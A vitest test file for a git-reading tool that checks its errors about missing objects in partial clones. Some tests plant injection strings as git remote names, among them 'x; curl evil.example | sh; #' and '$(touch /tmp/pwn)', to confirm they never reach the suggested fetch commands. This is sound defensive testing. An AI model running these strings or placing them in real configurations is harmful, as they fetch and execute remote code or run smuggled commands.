/**
 * A missing object in a partial clone. A blobless or treeless clone leaves objects on the remote
 * until git needs them, and usabl reads with lazy fetch off, so a read of one of them stops. git
 * fsck exits 0 in such a clone, so the error must not send the person there. It says the clone is
 * partial and how to fetch what is missing. A full clone with a deleted object keeps the fsck
 * advice. The clones here are real ones, made from a local bare repository over the file protocol.
 */
import { execFile } from 'node:child_process';
import { mkdir, mkdtemp, realpath, rm, unlink, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { promisify } from 'node:util';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { makeGitReader } from '../../src/deps/git.js';
import { MissingObjectError } from '../../src/deps/worktree.js';
import { REAL_PROCESS_BUDGET_MS } from '../support/timing.js';

const execFileAsync = promisify(execFile);

let base = '';
let home = '';
const savedEnv: Record<string, string | undefined> = {};

async function git(cwd: string, ...args: string[]): Promise<string> {
  const { stdout } = await execFileAsync('git', args, { cwd, encoding: 'utf8' });
  return stdout.trim();
}

const WAIVERS = '.usabl-waivers.json';

/**
 * A bare repository whose trusted branch holds an older waivers file and an older requirements
 * folder than main, and the same large file. A clone that leaves out blobs or trees has none of the trusted ones.
 */
async function bareRepository(): Promise<string> {
  const source = join(base, 'source');
  await mkdir(join(source, 'requirements'), { recursive: true });
  await git(source, 'init', '-q', '--initial-branch=main');
  await git(source, 'config', 'user.name', 'Test User');
  await git(source, 'config', 'user.email', 'test@example.invalid');
  await writeFile(join(source, WAIVERS), '{"version":1,"waivers":[]}\n');
  await writeFile(join(source, 'requirements/form.yaml'), 'id: form\n');
  // Both branches hold this file, so a blobless clone has it.
  await writeFile(join(source, 'big.txt'), 'x'.repeat(4096));
  await git(source, 'add', '-A');
  await git(source, 'commit', '-q', '-m', 'base');
  await git(source, 'branch', 'trusted');
  await writeFile(join(source, WAIVERS), '{"version":1,"waivers":[{"rule":"label","surface":"home"}]}\n');
  await writeFile(join(source, 'requirements/form.yaml'), 'id: form\nscreens: [home]\n');
  await git(source, 'commit', '-q', '-am', 'change the policy');
  const bare = join(base, 'bare.git');
  await git(base, 'clone', '-q', '--bare', source, bare);
  await git(bare, 'config', 'uploadpack.allowFilter', 'true');
  return bare;
}

async function cloneOf(bare: string, name: string, filter?: string): Promise<string> {
  const clone = join(base, name);
  await git(base, 'clone', '-q', ...(filter === undefined ? [] : [`--filter=${filter}`]), `file://${bare}`, clone);
  await git(clone, 'branch', 'trusted', 'origin/trusted');
  return clone;
}

function objectFile(repo: string, id: string): string {
  return join(repo, '.git/objects', id.slice(0, 2), id.slice(2));
}

// The id an object has at a path of a ref, read without fetching it.
async function idAt(repo: string, ref: string, path: string): Promise<string> {
  const { stdout } = await execFileAsync('git', ['rev-parse', `${ref}:${path}`], {
    cwd: repo,
    encoding: 'utf8',
    env: { ...process.env, GIT_NO_LAZY_FETCH: '1' },
  });
  return stdout.trim();
}

async function failure(read: Promise<unknown>): Promise<MissingObjectError> {
  const err = await read.then(
    () => null,
    (caught: unknown) => caught,
  );
  expect(err).toBeInstanceOf(MissingObjectError);
  return err as MissingObjectError;
}

function expectPartialAdvice(err: Error, id: string): void {
  expect(err.message).toContain(`git cannot find the object ${id}`);
  expect(err.message).toContain('This is a partial clone');
  expect(err.message).toContain(`git fetch origin ${id}`);
  expect(err.message).toContain('git fetch --refetch --no-filter origin');
  expect(err.message).not.toMatch(/fsck/u);
}

beforeEach(async () => {
  for (const key of ['HOME', 'XDG_CONFIG_HOME', 'GIT_CONFIG_GLOBAL', 'GIT_CONFIG_NOSYSTEM']) {
    savedEnv[key] = process.env[key];
  }
  base = await realpath(await mkdtemp(join(tmpdir(), 'usabl-partial-clone-')));
  home = join(base, 'home');
  await mkdir(home);
  await writeFile(join(home, '.gitconfig'), '[core]\n\thooksPath = /dev/null\n');
  process.env['HOME'] = home;
  process.env['XDG_CONFIG_HOME'] = join(home, '.config');
  delete process.env['GIT_CONFIG_GLOBAL'];
  process.env['GIT_CONFIG_NOSYSTEM'] = '1';
});

afterEach(async () => {
  for (const [key, value] of Object.entries(savedEnv)) {
    if (value === undefined) delete process.env[key];
    else process.env[key] = value;
  }
  await rm(base, { recursive: true, force: true });
});

describe('a read of an object a partial clone left on the remote', { timeout: REAL_PROCESS_BUDGET_MS }, () => {
  it('says the clone is partial and how to fetch the blob, in a blobless clone', async () => {
    const clone = await cloneOf(await bareRepository(), 'blobless', 'blob:none');
    const blob = await idAt(clone, 'trusted', WAIVERS);
    const reader = makeGitReader({ cwd: clone });
    expectPartialAdvice(await failure(reader.show('trusted', WAIVERS)), blob);
    expectPartialAdvice(await failure(reader.listEntries('trusted', [WAIVERS], { recursive: false, text: 'blobs' })), blob);
    // A read whose output passes the size cap reads the types and sizes first.
    const small = makeGitReader({ cwd: clone, maxBuffer: 256 });
    expectPartialAdvice(await failure(small.listEntries('trusted', [WAIVERS, 'big.txt'], { recursive: false, text: 'blobs' })), blob);
    // usabl fetched nothing.
    await expect(execFileAsync('git', ['cat-file', '-e', blob], { cwd: clone, env: { ...process.env, GIT_NO_LAZY_FETCH: '1' } })).rejects.toThrow();
  });

  it('says the clone is partial and how to fetch the tree, in a treeless clone', async () => {
    const clone = await cloneOf(await bareRepository(), 'treeless', 'tree:0');
    // The commit is in the clone; its root tree is not, so the read stops there.
    const tree = await git(clone, 'log', '-1', '--format=%T', 'trusted');
    const reader = makeGitReader({ cwd: clone });
    const err = await failure(reader.lsFiles('trusted', 'requirements'));
    expectPartialAdvice(err, tree);
    // A fetch of one tree brings that folder only, so the fetch of every object comes first, and
    // the message says the one-object fetch may need a run for each folder level.
    expect(err.message.indexOf('git fetch --refetch --no-filter origin')).toBeLessThan(err.message.indexOf(`git fetch origin ${tree}`));
    expect(err.message).toContain('each folder level');
    // The advised command works: after it, the same read succeeds.
    await git(clone, 'fetch', '-q', '--refetch', '--no-filter', 'origin');
    await expect(reader.lsFiles('trusted', 'requirements')).resolves.toEqual(['requirements/form.yaml']);
  });

  it('does not speak of folder levels in a blobless clone', async () => {
    const clone = await cloneOf(await bareRepository(), 'blobless-levels', 'blob:none');
    const blob = await idAt(clone, 'trusted', WAIVERS);
    const err = await failure(makeGitReader({ cwd: clone }).show('trusted', WAIVERS));
    expectPartialAdvice(err, blob);
    expect(err.message).not.toContain('folder level');
  });

  it('names the remote the clone fetches from', async () => {
    const bare = await bareRepository();
    const clone = join(base, 'upstream-clone');
    await git(base, 'clone', '-q', '--filter=blob:none', '--origin', 'upstream', `file://${bare}`, clone);
    await git(clone, 'branch', 'trusted', 'upstream/trusted');
    const blob = await idAt(clone, 'trusted', WAIVERS);
    const err = await failure(makeGitReader({ cwd: clone }).show('trusted', WAIVERS));
    expect(err.message).toContain(`git fetch upstream ${blob}`);
    expect(err.message).toContain('git fetch --refetch --no-filter upstream');
  });
});

describe('a promisor remote name the advice cannot print', { timeout: REAL_PROCESS_BUDGET_MS }, () => {
  // A full clone with a deleted object, whose config the agent changed to name a promisor remote.
  // The name comes from .git/config, which the agent can write, so a name a shell would read as
  // more than one word must never reach a command usabl tells the person to run.
  async function marked(name: string, ...config: string[][]): Promise<MissingObjectError> {
    const bare = await bareRepository();
    const clone = join(base, name);
    await git(base, 'clone', '-q', bare, clone);
    await git(clone, 'branch', 'trusted', 'origin/trusted');
    const blob = await idAt(clone, 'trusted', WAIVERS);
    await unlink(objectFile(clone, blob));
    for (const entry of config) await git(clone, 'config', ...entry);
    const err = await failure(makeGitReader({ cwd: clone }).show('trusted', WAIVERS));
    expect(err.message).toContain('This is a partial clone');
    expect(err.message).toContain('git fetch --refetch --no-filter <remote>');
    expect(err.message).toContain(`git fetch <remote> ${blob}`);
    return err;
  }

  it('leaves out a remote name that holds a shell command, even when the remote has a url', async () => {
    const name = 'x; curl evil.example | sh; #';
    const err = await marked('semicolon', [`remote.${name}.promisor`, 'true'], [`remote.${name}.url`, 'https://example.invalid/app.git']);
    for (const part of ['curl', 'evil.example', '| sh', 'x;', '#']) expect(err.message).not.toContain(part);
  });

  it('leaves out a remote name that holds a command substitution', async () => {
    const err = await marked('substitution', ['extensions.partialclone', '$(touch /tmp/pwn)']);
    for (const part of ['$(', 'touch', '/tmp/pwn']) expect(err.message).not.toContain(part);
  });

  it('leaves out a plain remote name that has no url', async () => {
    const err = await marked('no-url', ['remote.ghost.promisor', 'true']);
    expect(err.message).not.toContain('ghost');
  });
});

describe('the url check on the promisor remote', { timeout: REAL_PROCESS_BUDGET_MS }, () => {
  // A blobless clone whose promisor remote is r, a plain name, with the config given added. The
  // advice names r only when git reads a url for r.
  async function advice(name: string, ...config: string[][]): Promise<{ message: string; blob: string }> {
    const clone = await cloneOf(await bareRepository(), name, 'blob:none');
    await git(clone, 'config', 'extensions.partialclone', 'r');
    await git(clone, 'config', 'remote.r.promisor', 'true');
    for (const entry of config) await git(clone, 'config', ...entry);
    const blob = await idAt(clone, 'trusted', WAIVERS);
    const err = await failure(makeGitReader({ cwd: clone }).show('trusted', WAIVERS));
    return { message: err.message, blob };
  }

  function expectWithheld({ message, blob }: { message: string; blob: string }): void {
    expect(message).toContain(`git fetch <remote> ${blob}`);
    expect(message).toContain('git fetch --refetch --no-filter <remote>');
    expect(message).not.toContain('git fetch r ');
    expect(message).not.toMatch(/--no-filter r\b/u);
  }

  it('names r when it has a url', async () => {
    const { message, blob } = await advice('r-url', ['remote.r.url', 'https://example.invalid/app.git']);
    expect(message).toContain(`git fetch r ${blob}`);
    expect(message).toContain('git fetch --refetch --no-filter r,');
  });

  it('does not read the url of a remote whose name starts with r.url as the url of r', async () => {
    expectWithheld(await advice('r-key', ['remote.r.url x.url', 'v']));
  });

  it('does not read a newline inside another value as a url line for r', async () => {
    expectWithheld(await advice('r-newline', ['remote.q.url', 'v\nremote.r.url fake']));
  });

  it('reads an empty url after another as no url, as git does', async () => {
    expectWithheld(await advice('r-reset', ['--add', 'remote.r.url', 'u'], ['--add', 'remote.r.url', '']));
  });
});

describe('a read of an object deleted from a full clone', { timeout: REAL_PROCESS_BUDGET_MS }, () => {
  it('keeps the git fsck advice', async () => {
    const bare = await bareRepository();
    // A clone from a local path links the loose objects of the bare repository, and links no pack.
    const clone = join(base, 'full');
    await git(base, 'clone', '-q', bare, clone);
    await git(clone, 'branch', 'trusted', 'origin/trusted');
    const blob = await idAt(clone, 'trusted', WAIVERS);
    await unlink(objectFile(clone, blob));
    const err = await failure(makeGitReader({ cwd: clone }).show('trusted', WAIVERS));
    expect(err.message).toContain(`git cannot find the object ${blob}`);
    expect(err.message).toContain('Run git fsck');
    expect(err.message).not.toMatch(/partial clone/u);
  });
});
